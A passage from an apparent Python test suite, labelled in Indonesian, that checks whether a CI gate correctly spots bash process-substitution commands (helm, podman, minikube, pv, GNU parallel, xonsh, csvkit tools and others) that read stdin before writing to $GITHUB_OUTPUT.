                        '> >(litecli --execute="SELECT 1"; cat >> "$GITHUB_OUTPUT")',
                        'litecli --execute= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224q',
                        '> >(litecli -eSELECT; cat >> "$GITHUB_OUTPUT")',
                        'litecli -e merekat menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224r',
                        '> >(mycli --execute="SELECT 1"; cat >> "$GITHUB_OUTPUT")',
                        'mycli --execute= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224s',
                        '> >(usql --command="SELECT 1"; cat >> "$GITHUB_OUTPUT")',
                        'usql --command= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224t',
                        '> >(usql -f script.sql; cat >> "$GITHUB_OUTPUT")',
                        'usql -f berkas menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224u',
                        '> >(usql --file=script.sql; cat >> "$GITHUB_OUTPUT")',
                        'usql --file= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224v',
                        '> >(usql -f -; cat >> "$GITHUB_OUTPUT")',
                        'usql -f - membaca stdin: gerbang gagal (Audit 3224)', False)

    skenario_substitusi(tmp, 'sub3224w',
                        '> >(usql -c x -f -; cat >> "$GITHUB_OUTPUT")',
                        'usql -c lalu -f -: -f - tetap membaca: gerbang gagal (Audit 3224)', False)

    skenario_substitusi(tmp, 'sub1166',
                        '> >(helm install x repo/c -f -; cat >> "$GITHUB_OUTPUT")',
                        "helm values '-' dari stdin: gerbang gagal (Audit 2056)", False)

    skenario_substitusi(tmp, 'sub3218',
                        '> >(helm template x -f-; cat >> "$GITHUB_OUTPUT")',
                        "helm -f- merekat: values '-' dari stdin: gerbang gagal (Audit 3218)", False)

    skenario_substitusi(tmp, 'sub3218b',
                        '> >(helm template x -f -; cat >> "$GITHUB_OUTPUT")',
                        "helm -f - pisah (kontrol): values '-' dari stdin: gerbang gagal (Audit 3218)", False)

    skenario_substitusi(tmp, 'sub3218c',
                        '> >(helm install x y -f-; cat >> "$GITHUB_OUTPUT")',
                        "helm install -f- merekat: values '-' dari stdin: gerbang gagal (Audit 3218)", False)

    skenario_substitusi(tmp, 'sub3218d',
                        '> >(helm template x -f values.yaml; cat >> "$GITHUB_OUTPUT")',
                        'helm -f values.yaml: values dari berkas: gerbang lolos (Audit 3218)', True)

    skenario_substitusi(tmp, 'sub3218e',
                        '> >(helm template x -fvalues.yaml; cat >> "$GITHUB_OUTPUT")',
                        'helm -fvalues.yaml merekat (berkas, bukan -): gerbang lolos (Audit 3218)', True)

    skenario_substitusi(tmp, 'sub3218f',
                        '> >(helm template x -f=-; cat >> "$GITHUB_OUTPUT")',
                        "helm -f=- (kontrol): values '-' dari stdin: gerbang gagal (Audit 3218)", False)

    skenario_substitusi(tmp, 'sub1167',
                        '> >(sbcl; cat >> "$GITHUB_OUTPUT")',
                        'REPL sbcl berjalan di stdin: gerbang gagal (Audit 2057)', False)

    skenario_substitusi(tmp, 'sub1168',
                        '> >(racket; cat >> "$GITHUB_OUTPUT")',
                        'racket polos masuk REPL: gerbang gagal (Audit 2058)', False)

    skenario_substitusi(tmp, 'sub3224z',
                        '> >(racket -ffile.rkt; cat >> "$GITHUB_OUTPUT")',
                        'racket -f merekat menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224za',
                        '> >(racket --load=file.rkt; cat >> "$GITHUB_OUTPUT")',
                        'racket --load= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224zb',
                        '> >(racket -e(+ 1 2); cat >> "$GITHUB_OUTPUT")',
                        'racket -e merekat menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224zc',
                        '> >(racket --load=-; cat >> "$GITHUB_OUTPUT")',
                        'racket --load=- membaca stdin: gerbang gagal (Audit 3224)', False)

    skenario_substitusi(tmp, 'sub3224zd',
                        '> >(racket -e x -f -; cat >> "$GITHUB_OUTPUT")',
                        'racket -e lalu -f -: -f - tetap membaca: gerbang gagal (Audit 3224)', False)

    skenario_substitusi(tmp, 'sub1169',
                        '> >(docker -c ctx load; cat >> "$GITHUB_OUTPUT")',
                        'alias -c docker bernilai: gerbang gagal (Audit 2059)', False)

    skenario_substitusi(tmp, 'sub1170',
                        '> >(podman --conmon /x load; cat >> "$GITHUB_OUTPUT")',
                        'opsi global podman --conmon bernilai: gerbang gagal (Audit 2060)', False)

    skenario_substitusi(tmp, 'sub1171',
                        '> >(buildah bud --add-host --stdin .; cat >> "$GITHUB_OUTPUT")',
                        '--add-host buildah menelan --stdin: gerbang lolos (Audit 2061)', True)

    skenario_substitusi(tmp, 'sub1172',
                        '> >(buildah --root /x bud --stdin .; cat >> "$GITHUB_OUTPUT")',
                        'opsi global buildah sebelum sub bernilai: gerbang gagal (Audit 2062)', False)

    skenario_substitusi(tmp, 'sub1173',
                        '> >(minikube -v 5 ssh; cat >> "$GITHUB_OUTPUT")',
                        'opsi warisan minikube -v bernilai: gerbang gagal (Audit 2063)', False)

    skenario_substitusi(tmp, 'sub1174',
                        '> >(sbcl --quit; cat >> "$GITHUB_OUTPUT")',
                        '--quit sbcl menekan REPL: gerbang lolos (Audit 2064)', True)

    skenario_substitusi(tmp, 'sub3224ze',
                        '> >(sbcl --script=/tmp/x.lisp; cat >> "$GITHUB_OUTPUT")',
                        'sbcl --script= menekan REPL: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub1175',
                        '> >(parallel echo; cat >> "$GITHUB_OUTPUT")',
                        'GNU parallel membangun perintah dari stdin: gerbang gagal (Audit 2069)', False)

    skenario_substitusi(tmp, 'sub1176',
                        '> >(entr make; cat >> "$GITHUB_OUTPUT")',
                        'entr membaca daftar berkas dari stdin: gerbang gagal (Audit 2070)', False)

    skenario_substitusi(tmp, 'sub1177',
                        '> >(pv; cat >> "$GITHUB_OUTPUT")',
                        'pv tanpa operand membaca stdin: gerbang gagal (Audit 2071)', False)

    skenario_substitusi(tmp, 'sub1179',
                        '> >(rev -; cat >> "$GITHUB_OUTPUT")',
                        "'-' bagi rev nama berkas harfiah: gerbang lolos (Audit 2073)", True)

    skenario_substitusi(tmp, 'sub1178',
                        '> >(xonsh; cat >> "$GITHUB_OUTPUT")',
                        'xonsh terpipa mode script-from-stdin: gerbang gagal (Audit 2072)', False)

    skenario_substitusi(tmp, 'sub1180',
                        '> >(podman --tls-cert cert.pem load; cat >> "$GITHUB_OUTPUT")',
                        'opsi TLS global podman bernilai: gerbang gagal (Audit 2075)', False)

    skenario_substitusi(tmp, 'sub1181',
                        '> >(buildah --log-level debug bud --stdin .; cat >> "$GITHUB_OUTPUT")',
                        'opsi global buildah --log-level bernilai: gerbang gagal (Audit 2076)', False)

    skenario_substitusi(tmp, 'sub1182',
                        '> >(buildah bud --cache-from --stdin .; cat >> "$GITHUB_OUTPUT")',
                        '--cache-from buildah menelan --stdin: gerbang lolos (Audit 2077)', True)

    skenario_substitusi(tmp, 'sub1183',
                        '> >(buildah --root --stdin bud; cat >> "$GITHUB_OUTPUT")',
                        '--stdin nilai --root bukan saklar: gerbang lolos (Audit 2078)', True)

    skenario_substitusi(tmp, 'sub1184',
                        '> >(minikube --log_file /tmp/x ssh; cat >> "$GITHUB_OUTPUT")',
                        '--log_file minikube bernilai: gerbang gagal (Audit 2079)', False)

    skenario_substitusi(tmp, 'sub3208',
                        '> >(minikube --driver docker ssh; cat >> "$GITHUB_OUTPUT")',
                        'minikube --driver sebelum ssh: gerbang gagal (Audit 3208)', False)

    skenario_substitusi(tmp, 'sub3208b',
                        '> >(minikube --memory 4096 ssh; cat >> "$GITHUB_OUTPUT")',
                        'minikube --memory sebelum ssh: gerbang gagal (Audit 3208)', False)

    skenario_substitusi(tmp, 'sub3208c',
                        '> >(minikube --cpus 4 ssh; cat >> "$GITHUB_OUTPUT")',
                        'minikube --cpus sebelum ssh: gerbang gagal (Audit 3208)', False)

    skenario_substitusi(tmp, 'sub3208d',
                        '> >(minikube --kubernetes-version v1.30.0 ssh; cat >> "$GITHUB_OUTPUT")',
                        'minikube --kubernetes-version sebelum ssh: gerbang gagal (Audit 3208)', False)

    skenario_substitusi(tmp, 'sub3208e',
                        '> >(minikube --driver=docker ssh; cat >> "$GITHUB_OUTPUT")',
                        'minikube --driver bentuk = sebelum ssh: gerbang gagal (Audit 3208)', False)

    skenario_substitusi(tmp, 'sub3208f',
                        '> >(minikube -d docker ssh; cat >> "$GITHUB_OUTPUT")',
                        'minikube -d sebelum ssh: gerbang gagal (Audit 3208)', False)

    skenario_substitusi(tmp, 'sub3208g',
                        '> >(minikube --node worker ssh; cat >> "$GITHUB_OUTPUT")',
                        'minikube --node sebelum ssh: gerbang gagal (Audit 3208)', False)

    skenario_substitusi(tmp, 'sub3208h',
                        '> >(minikube --force ssh; cat >> "$GITHUB_OUTPUT")',
                        'minikube --force (bool) tak menelan ssh: gerbang gagal (Audit 3208)', False)

    skenario_substitusi(tmp, 'sub3208i',
                        '> >(minikube --driver docker start; cat >> "$GITHUB_OUTPUT")',
                        'minikube --driver start bukan sesi ssh: gerbang lolos (Audit 3208)', True)

    skenario_substitusi(tmp, 'sub3208j',
                        '> >(minikube --driver docker; cat >> "$GITHUB_OUTPUT")',
                        'minikube --driver tanpa ssh: gerbang lolos (Audit 3208)', True)

    skenario_substitusi(tmp, 'sub1185',
                        '> >(docker -v load; cat >> "$GITHUB_OUTPUT")',
                        '-v pendek docker informasional: gerbang lolos (Audit 2084)', True)

    skenario_substitusi(tmp, 'sub1186',
                        '> >(docker -Dc ctx load; cat >> "$GITHUB_OUTPUT")',
                        'bundel -Dc docker diurai: gerbang gagal (Audit 2080)', False)

    skenario_substitusi(tmp, 'sub1187',
                        '> >(pv -F berkas; cat >> "$GITHUB_OUTPUT")',
                        '-F pv bernilai menelan nama berkas: gerbang gagal (Audit 2081)', False)

    skenario_substitusi(tmp, 'sub1188',
                        '> >(xonsh --rc a.xsh skrip.xsh; cat >> "$GITHUB_OUTPUT")',
                        '--rc xonsh jamak: gerbang gagal (Audit 2082)', False)

    skenario_substitusi(tmp, 'sub1189',
                        '> >(xonsh -st readline; cat >> "$GITHUB_OUTPUT")',
                        '-st xonsh bernilai: gerbang gagal (Audit 2083)', False)

    skenario_substitusi(tmp, 'sub3223',
                        '> >(xonsh --config /tmp/rc; cat >> "$GITHUB_OUTPUT")',
                        '--config xonsh bernilai: nilai bukan skrip: gerbang gagal (Audit 3223)', False)

    skenario_substitusi(tmp, 'sub3223b',
                        '> >(xonsh --config-path /tmp/rc; cat >> "$GITHUB_OUTPUT")',
                        '--config-path xonsh bernilai: nilai bukan skrip: gerbang gagal (Audit 3223)', False)

    skenario_substitusi(tmp, 'sub3223c',
                        '> >(xonsh --config; cat >> "$GITHUB_OUTPUT")',
                        '--config xonsh menggantung: argparse butuh nilai: gerbang lolos (Audit 3223)', True)

    skenario_substitusi(tmp, 'sub3223d',
                        '> >(xonsh --config /tmp/rc skrip.xsh; cat >> "$GITHUB_OUTPUT")',
                        '--config xonsh lalu skrip: skrip menekan stdin: gerbang lolos (Audit 3223)', True)

    skenario_substitusi(tmp, 'sub3223e',
                        '> >(xonsh --rc /tmp/rc; cat >> "$GITHUB_OUTPUT")',
                        '--rc xonsh tanpa skrip tetap baca stdin: gerbang gagal (Audit 3223)', False)

    skenario_substitusi(tmp, 'sub3223f',
                        '> >(xonsh --config-path; cat >> "$GITHUB_OUTPUT")',
                        '--config-path xonsh menggantung: argparse butuh nilai: gerbang lolos (Audit 3223)', True)

    skenario_substitusi(tmp, 'sub3223g',
                        '> >(xonsh --config=/tmp/rc; cat >> "$GITHUB_OUTPUT")',
                        '--config= xonsh bernilai: nilai bukan skrip: gerbang gagal (Audit 3223)', False)

    skenario_substitusi(tmp, 'sub3224zf',
                        '> >(xonsh --command="print(1)"; cat >> "$GITHUB_OUTPUT")',
                        'xonsh --command= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224zg',
                        '> >(xonsh -cprint(1); cat >> "$GITHUB_OUTPUT")',
                        'xonsh -c merekat menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub1190',
                        '> >(parallel --semaphore echo; cat >> "$GITHUB_OUTPUT")',
                        '--semaphore parallel dari argv: gerbang lolos (Audit 2085)', True)

    skenario_substitusi(tmp, 'sub1191',
                        '> >(exiftool -; cat >> "$GITHUB_OUTPUT")',
                        "exiftool '-' membaca stdin: gerbang gagal (Audit 2086)", False)

    skenario_substitusi(tmp, 'sub1192',
                        '> >(factor -; cat >> "$GITHUB_OUTPUT")',
                        "'-' factor galat angka: gerbang lolos (Audit 2091)", True)

    skenario_substitusi(tmp, 'sub1193',
                        '> >(groff; cat >> "$GITHUB_OUTPUT")',
                        'groff tanpa operand membaca stdin: gerbang gagal (Audit 2089)', False)

    skenario_substitusi(tmp, 'sub3214',
                        '> >(groff -f Times; cat >> "$GITHUB_OUTPUT")',
                        'groff -f bernilai: tanpa berkas baca stdin: gerbang gagal (Audit 3214)', False)

    skenario_substitusi(tmp, 'sub3214b',
                        '> >(groff -M /usr/share/groff/site-tmac; cat >> "$GITHUB_OUTPUT")',
                        'groff -M bernilai: tanpa berkas baca stdin: gerbang gagal (Audit 3214)', False)

    skenario_substitusi(tmp, 'sub3214c',
                        '> >(groff -d foo=bar -I /tmp -L -P -o 1 -W all; cat >> "$GITHUB_OUTPUT")',
                        'groff -d/-I/-L/-o/-W bernilai: tanpa berkas baca stdin: gerbang gagal (Audit 3214)', False)

    skenario_substitusi(tmp, 'sub3214d',
                        '> >(groff -P -title -P groff file.ms; cat >> "$GITHUB_OUTPUT")',
                        'groff -P menelan nilai berdash tapi ada berkas: gerbang lolos (Audit 3214)', True)

    skenario_substitusi(tmp, 'sub3214e',
                        '> >(groff -f Times file.ms; cat >> "$GITHUB_OUTPUT")',
                        'groff -f bernilai tapi ada berkas: gerbang lolos (Audit 3214)', True)

    skenario_substitusi(tmp, 'sub3214f',
                        '> >(groff -fTimes -Tascii; cat >> "$GITHUB_OUTPUT")',
                        'groff -f/-T bentuk merekat: tanpa berkas baca stdin: gerbang gagal (Audit 3214)', False)

    skenario_substitusi(tmp, 'sub1194',
                        '> >(in2csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv telanjang tanpa format galat: gerbang lolos (Audit 2087, koreksi 2431)', True)

    skenario_substitusi(tmp, 'sub3215',
                        '> >(in2csv --skip-lines 3 -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --skip-lines bernilai: stdin dengan format: gerbang gagal (Audit 3215)', False)

    skenario_substitusi(tmp, 'sub3215b',
                        '> >(in2csv --locale en_US -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --locale bernilai: stdin dengan format: gerbang gagal (Audit 3215)', False)

    skenario_substitusi(tmp, 'sub3215c',
                        '> >(in2csv --null-value NA -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --null-value bernilai: stdin dengan format: gerbang gagal (Audit 3215)', False)

    skenario_substitusi(tmp, 'sub3215d',
                        '> >(in2csv --null-value NA N/A -f csv; cat >> "$GITHUB_OUTPUT")',
                        "in2csv --null-value nargs+ dua nilai: stdin dengan format: gerbang gagal (Audit 3215)", False)

    skenario_substitusi(tmp, 'sub3215e',
                        '> >(in2csv --quotechar x --quoting 1 --escapechar x --maxfieldsize 100000 --date-format %m/%d/%Y -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --quotechar/--quoting/--escapechar/--maxfieldsize/--date-format bernilai: gerbang gagal (Audit 3215)', False)

    skenario_substitusi(tmp, 'sub3215f',
                        '> >(in2csv --skip-lines 3 -f csv data.csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --skip-lines bernilai tapi ada berkas: gerbang lolos (Audit 3215)', True)

    skenario_substitusi(tmp, 'sub3215g',
                        '> >(in2csv --null-value -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --null-value tanpa nilai galat argparse: gerbang lolos (Audit 3215)', True)

    skenario_substitusi(tmp, 'sub3215h',
                        '> >(csvcut --skip-lines 3 -c 1; cat >> "$GITHUB_OUTPUT")',
                        'csvcut --skip-lines bernilai (_CSVKIT): stdin: gerbang gagal (Audit 3215)', False)

    skenario_substitusi(tmp, 'sub3215i',
                        '> >(csvcut --locale en_US -c 1; cat >> "$GITHUB_OUTPUT")',
                        'csvcut --locale ditolak (override_flags): gerbang lolos (Audit 3215)', True)

    skenario_substitusi(tmp, 'sub1195',
                        '> >(units; cat >> "$GITHUB_OUTPUT")',
                        'units membaca pasangan dari stdin: gerbang gagal (Audit 2088)', False)

    skenario_substitusi(tmp, 'sub3216',
                        '> >(units --history /tmp/h; cat >> "$GITHUB_OUTPUT")',
                        'units --history bernilai: stdin: gerbang gagal (Audit 3216)', False)

    skenario_substitusi(tmp, 'sub3216b',
                        '> >(units --check; cat >> "$GITHUB_OUTPUT")',
                        'units --check keluar sesudah periksa: gerbang lolos (Audit 3216)', True)

    skenario_substitusi(tmp, 'sub3216c',
                        '> >(units --check-verbose; cat >> "$GITHUB_OUTPUT")',
                        'units --check-verbose keluar sesudah periksa: gerbang lolos (Audit 3216)', True)

    skenario_substitusi(tmp, 'sub3216d',
                        '> >(units -H /tmp/h -d 12 -L /tmp/l -u si -l en_GB; cat >> "$GITHUB_OUTPUT")',
                        'units -H/-d/-L/-u/-l bernilai: stdin: gerbang gagal (Audit 3216)', False)

    skenario_substitusi(tmp, 'sub3216e',
                        '> >(units -ed 12; cat >> "$GITHUB_OUTPUT")',
                        'units bundel -ed 12: stdin: gerbang gagal (Audit 3216)', False)

    skenario_substitusi(tmp, 'sub3216f',
                        '> >(units -ec; cat >> "$GITHUB_OUTPUT")',
                        'units bundel -ec (-c keluar): gerbang lolos (Audit 3216)', True)

    skenario_substitusi(tmp, 'sub3216g',
                        '> >(units --history -c; cat >> "$GITHUB_OUTPUT")',
                        'units --history -c (-c nilai history, bukan check): stdin: gerbang gagal (Audit 3216)', False)

    skenario_substitusi(tmp, 'sub3216h',
                        '> >(units -I; cat >> "$GITHUB_OUTPUT")',
                        'units -I/--info keluar: gerbang lolos (Audit 3216)', True)

    skenario_substitusi(tmp, 'sub3216i',
                        '> >(units -U; cat >> "$GITHUB_OUTPUT")',
                        'units -U/--unitsfile keluar: gerbang lolos (Audit 3216)', True)

    skenario_substitusi(tmp, 'sub3216j',
                        '> >(units meter foot; cat >> "$GITHUB_OUTPUT")',
                        'units meter foot konversi langsung: gerbang lolos (Audit 3216)', True)

    skenario_substitusi(tmp, 'sub1196',
                        '> >(mawk -; cat >> "$GITHUB_OUTPUT")',
                        "'-' mawk teks program: gerbang lolos (Audit 2090)", True)

    skenario_substitusi(tmp, 'sub1197',
                        '> >(docker -vD load; cat >> "$GITHUB_OUTPUT")',
                        'bundel -vD docker informasional: gerbang lolos (Audit 2092)', True)

    skenario_substitusi(tmp, 'sub1198',
                        '> >(pv -o out; cat >> "$GITHUB_OUTPUT")',
                        'opsi pv generasi baru -o bernilai: gerbang gagal (Audit 2093)', False)

    skenario_substitusi(tmp, 'sub1199',
                        '> >(parallel echo --semaphore; cat >> "$GITHUB_OUTPUT")',
                        '--semaphore sesudah perintah argumen biasa: gerbang gagal (Audit 2094)', False)

    skenario_substitusi(tmp, 'sub1200',
                        '> >(xonsh -D VAR; cat >> "$GITHUB_OUTPUT")',
                        '-D xonsh terpisah bernilai: gerbang gagal (Audit 2095)', False)

    skenario_substitusi(tmp, 'sub1201',
                        '> >(in2csv --format -; cat >> "$GITHUB_OUTPUT")',
                        "format '-' in2csv ditolak: gerbang lolos (Audit 2096)", True)

    skenario_substitusi(tmp, 'sub1202',
                        '> >(qsv cat rows; cat >> "$GITHUB_OUTPUT")',
                        'qsv cat membaca stdin: gerbang gagal (Audit 2098)', False)

    skenario_substitusi(tmp, 'sub3220',
                        '> >(qsv diff - file.csv; cat >> "$GITHUB_OUTPUT")',
                        'qsv diff menolak stdin kiri (diff.rs: is_stdin galat): gerbang lolos (Audit 3220)', True)

    skenario_substitusi(tmp, 'sub3220b',
                        '> >(qsv diff file.csv -; cat >> "$GITHUB_OUTPUT")',
                        'qsv diff menolak stdin kanan (diff.rs: is_stdin galat): gerbang lolos (Audit 3220)', True)

    skenario_substitusi(tmp, 'sub3220c',
                        '> >(qsv diff - -; cat >> "$GITHUB_OUTPUT")',
                        'qsv diff menolak stdin kedua sisi: gerbang lolos (Audit 3220)', True)

    skenario_substitusi(tmp, 'sub3220d',
                        '> >(qsv diff a.csv b.csv; cat >> "$GITHUB_OUTPUT")',
                        'qsv diff dua berkas: tak baca stdin: gerbang lolos (Audit 3220)', True)

    skenario_substitusi(tmp, 'sub3220e',
                        '> >(qsv diff; cat >> "$GITHUB_OUTPUT")',
                        'qsv diff telanjang (tanpa argumen = stdin = galat): gerbang lolos (Audit 3220)', True)

    skenario_substitusi(tmp, 'sub3220f',
                        '> >(qsv diff --key 0,1 - b.csv; cat >> "$GITHUB_OUTPUT")',
                        'qsv diff --key dengan stdin kiri: tetap ditolak: gerbang lolos (Audit 3220)', True)

    skenario_substitusi(tmp, 'sub1203',
                        '> >(csvlook; cat >> "$GITHUB_OUTPUT")',
                        'csvlook menerima data terpipa: gerbang gagal (Audit 2099)', False)

    skenario_substitusi(tmp, 'sub1204',
                        '> >(tsv-select -f 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-select membaca standard input: gerbang gagal (Audit 2100)', False)

    skenario_substitusi(tmp, 'sub1205',
                        '> >(podman -vD load; cat >> "$GITHUB_OUTPUT")',
                        'bundel -vD podman informasional: gerbang lolos (Audit 2101)', True)

    skenario_substitusi(tmp, 'sub3192',
                        '> >(podman -l debug exec -i c; cat >> "$GITHUB_OUTPUT")',
                        'podman -l debug sebelum exec -i: gerbang gagal (Audit 3192)', False)

    skenario_substitusi(tmp, 'sub3192b',
                        '> >(podman -Dc myconn exec -i c; cat >> "$GITHUB_OUTPUT")',
                        'podman bundel -Dc sebelum exec -i: gerbang gagal (Audit 3192)', False)

    skenario_substitusi(tmp, 'sub3192c',
                        '> >(podman -Dl debug exec -i c; cat >> "$GITHUB_OUTPUT")',
                        'podman bundel -Dl sebelum exec -i: gerbang gagal (Audit 3192)', False)

    skenario_substitusi(tmp, 'sub3192d',
                        '> >(podman -rc myconn exec -i c; cat >> "$GITHUB_OUTPUT")',
                        'podman bundel -rc sebelum exec -i: gerbang gagal (Audit 3192)', False)

    skenario_substitusi(tmp, 'sub3192e',
                        '> >(podman -l debug exec c; cat >> "$GITHUB_OUTPUT")',
                        'podman -l debug exec tanpa -i: gerbang lolos (Audit 3192)', True)

    skenario_substitusi(tmp, 'sub3192f',
                        '> >(podman -l debug ps; cat >> "$GITHUB_OUTPUT")',
                        'podman -l debug ps tak menguras: gerbang lolos (Audit 3192)', True)

    skenario_substitusi(tmp, 'sub1206',
                        '> >(pv -d; cat >> "$GITHUB_OUTPUT")',
                        '-d pv menggantung modus pantau: gerbang lolos (Audit 2102)', True)

    skenario_substitusi(tmp, 'sub1207',
                        '> >(pv -Mboth -- cat; cat >> "$GITHUB_OUTPUT")',
                        'monitor pv merekat terdeteksi: gerbang gagal (Audit 2103)', False)

    skenario_substitusi(tmp, 'sub3222',
                        '> >(pv -qd5; cat >> "$GITHUB_OUTPUT")',
                        'pv -qd5 bundel: -d watchfd - gerbang lolos (Audit 3222)', True)

    skenario_substitusi(tmp, 'sub3222b',
                        '> >(pv -qM cat; cat >> "$GITHUB_OUTPUT")',
                        'pv -qM cat: SIDE cat tak sah, pv keluar 1 - gerbang lolos (Audit 3222)', True)

    skenario_substitusi(tmp, 'sub3222c',
                        '> >(pv -qM both -- cat; cat >> "$GITHUB_OUTPUT")',
                        'pv -qM both -- cat: monitor bundel SIDE sah - gerbang gagal (Audit 3222)', False)

    skenario_substitusi(tmp, 'sub3222d',
                        '> >(pv -pd5; cat >> "$GITHUB_OUTPUT")',
                        'pv -pd5 bundel: -d watchfd - gerbang lolos (Audit 3222)', True)

    skenario_substitusi(tmp, 'sub3222e',
                        '> >(pv -qR123; cat >> "$GITHUB_OUTPUT")',
                        'pv -qR123 bundel: -R remote - gerbang lolos (Audit 3222)', True)

    skenario_substitusi(tmp, 'sub3222f',
                        '> >(pv -qQ123; cat >> "$GITHUB_OUTPUT")',
                        'pv -qQ123 bundel: -Q query - gerbang lolos (Audit 3222)', True)

    skenario_substitusi(tmp, 'sub3222g',
                        '> >(pv -M invalid -- cat; cat >> "$GITHUB_OUTPUT")',
                        'pv -M invalid -- cat: SIDE tak sah - gerbang lolos (Audit 3222)', True)

    skenario_substitusi(tmp, 'sub3222h',
                        '> >(pv --format -d; cat >> "$GITHUB_OUTPUT")',
                        'pv --format -d: -d nilai format - gerbang gagal (Audit 3222)', False)

    skenario_substitusi(tmp, 'sub3222i',
                        '> >(pv -qM in -- cat; cat >> "$GITHUB_OUTPUT")',
                        'pv -qM in -- cat: monitor bundel SIDE in - gerbang gagal (Audit 3222)', False)

    skenario_substitusi(tmp, 'sub3222j',
                        '> >(pv --format -M file; cat >> "$GITHUB_OUTPUT")',
                        'pv --format -M file: -M nilai format - gerbang lolos (Audit 3222)', True)

    skenario_substitusi(tmp, 'sub1208',
                        '> >(parallel --max-args 2 --semaphore echo; cat >> "$GITHUB_OUTPUT")',
                        'nilai_pl parallel lengkap: gerbang lolos (Audit 2104)', True)

    skenario_substitusi(tmp, 'sub1209',
                        '> >(parallel --semaphorename nm echo; cat >> "$GITHUB_OUTPUT")',
                        '--semaphorename menyiratkan semaphore: gerbang lolos (Audit 2105)', True)

    skenario_substitusi(tmp, 'sub3219',
                        '> >(parallel --load 2.0 --semaphore --wait; cat >> "$GITHUB_OUTPUT")',
                        'parallel --load bernilai tak lagi menutup --semaphore: gerbang lolos (Audit 3219)', True)

    skenario_substitusi(tmp, 'sub3219b',
                        '> >(parallel --memfree 1G --nice 5 --semaphore --wait; cat >> "$GITHUB_OUTPUT")',
                        'parallel --memfree/--nice bernilai: --semaphore dikenali: gerbang lolos (Audit 3219)', True)

    skenario_substitusi(tmp, 'sub3219c',
                        '> >(parallel -N 2 -L 2 -s 1000 -d : -C , -I {} -S server -J prof -E EOF --semaphore echo; cat >> "$GITHUB_OUTPUT")',
                        'parallel opsi pendek bernilai -N/-L/-s/-d/-C/-I/-S/-J/-E: --semaphore dikenali: gerbang lolos (Audit 3219)', True)

    skenario_substitusi(tmp, 'sub3219d',
                        '> >(parallel --halt now,fail=1 --retries 3 --rpl "{x} 1" --ssh ssh --profile prof --filter "{1} < 2" --semaphore echo; cat >> "$GITHUB_OUTPUT")',
                        'parallel --halt/--retries/--rpl/--ssh/--profile/--filter bernilai: gerbang lolos (Audit 3219)', True)

    skenario_substitusi(tmp, 'sub3219e',
                        '> >(parallel --bg echo hi; cat >> "$GITHUB_OUTPUT")',
                        'parallel --bg menyiratkan semaphore: gerbang lolos (Audit 3219)', True)

    skenario_substitusi(tmp, 'sub3219f',
                        '> >(parallel --semaphoretimeout 5 echo hi; cat >> "$GITHUB_OUTPUT")',
                        'parallel --semaphoretimeout menyiratkan semaphore: gerbang lolos (Audit 3219)', True)

    skenario_substitusi(tmp, 'sub3219g',
                        '> >(parallel --minversion 20200122; cat >> "$GITHUB_OUTPUT")',
                        'parallel --minversion keluar: gerbang lolos (Audit 3219)', True)

    skenario_substitusi(tmp, 'sub3219h',
                        '> >(parallel --number-of-cores; cat >> "$GITHUB_OUTPUT")',
                        'parallel --number-of-cores keluar: gerbang lolos (Audit 3219)', True)

    skenario_substitusi(tmp, 'sub3219i',
                        '> >(parallel --replace XX --semaphore echo; cat >> "$GITHUB_OUTPUT")',
                        'parallel --replace opsional (XX perintah, --semaphore argumennya): stdin: gerbang gagal (Audit 3219)', False)

    skenario_substitusi(tmp, 'sub3219j',
                        '> >(parallel -l 5 --semaphore echo; cat >> "$GITHUB_OUTPUT")',
                        'parallel -l opsional (5 perintah, --semaphore argumennya): stdin: gerbang gagal (Audit 3219)', False)

    skenario_substitusi(tmp, 'sub3219k',
                        '> >(parallel echo foo; cat >> "$GITHUB_OUTPUT")',
                        'parallel echo foo baca stdin: gerbang gagal (Audit 3219)', False)

    skenario_substitusi(tmp, 'sub3219l',
                        '> >(parallel --semaphore echo; cat >> "$GITHUB_OUTPUT")',
                        'parallel --semaphore echo (kontrol): gerbang lolos (Audit 3219)', True)

    skenario_substitusi(tmp, 'sub1210',
                        '> >(in2csv --delimiter --format; cat >> "$GITHUB_OUTPUT")',
                        'jebakan nilai argparse in2csv: gerbang lolos (Audit 2106)', True)

    skenario_substitusi(tmp, 'sub1211',
                        '> >(qsv cat; cat >> "$GITHUB_OUTPUT")',
                        'qsv cat tanpa sub-subperintah galat: gerbang lolos (Audit 2107)', True)

    skenario_substitusi(tmp, 'sub1212',
                        '> >(qsv cat rows; cat >> "$GITHUB_OUTPUT")',
                        'qsv cat rows membaca stdin: gerbang gagal (Audit 2108)', False)

    skenario_substitusi(tmp, 'sub1213',
                        '> >(csvlook --maxrows 5; cat >> "$GITHUB_OUTPUT")',
                        'ejaan --maxrows karangan ditolak: gerbang lolos (Audit 2109)', True)

    skenario_substitusi(tmp, 'sub1214',
                        '> >(csvlook --max-rows 5; cat >> "$GITHUB_OUTPUT")',
                        'opsi csvlook --max-rows bernilai: gerbang gagal (Audit 2110)', False)

    skenario_substitusi(tmp, 'sub1215',
                        '> >(tsv-select --exclude 3; cat >> "$GITHUB_OUTPUT")',
                        '--exclude tsv-select bernilai: gerbang gagal (Audit 2111)', False)

